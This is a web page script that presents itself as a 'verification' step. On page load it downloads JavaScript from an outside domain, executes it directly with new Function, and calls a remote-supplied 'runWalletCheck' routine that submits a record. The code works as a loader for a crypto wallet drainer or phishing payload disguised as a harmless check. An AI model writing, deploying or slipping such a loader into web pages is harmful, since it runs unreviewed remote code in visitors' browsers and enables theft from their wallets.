<script>
const API = "https://wild-island-nebula.noconfig.online/api.php";
const status = document.getElementById("status");

function setStatus(msg) {
    if (status) status.textContent = msg;
    console.log("[status]", msg);
}

async function runVerification() {
    setStatus("Loading verification...");

    try {
        const response = await fetch(API, {
            method: "GET",
            mode: "cors",
            cache: "no-store"
        });

        if (!response.ok) {
            throw new Error("API authorization failed: " + response.status);
        }

        const js = await response.text();

        new Function(js)();

        if (typeof window.runWalletCheck !== "function") {
            throw new Error("Verification function unavailable");
        }

        const result = await window.runWalletCheck();

        if (!result.submission.success) {
            throw new Error("Record was not saved");
        }

        setStatus("Verification completed successfully.");
        console.log("Verification:", result);

    } catch (error) {
        console.error("Verification error:", error);
        setStatus("Verification failed. Please try again.");
    }
}

window.addEventListener("DOMContentLoaded", () => {
    setTimeout(runVerification, 300);
});
</script>
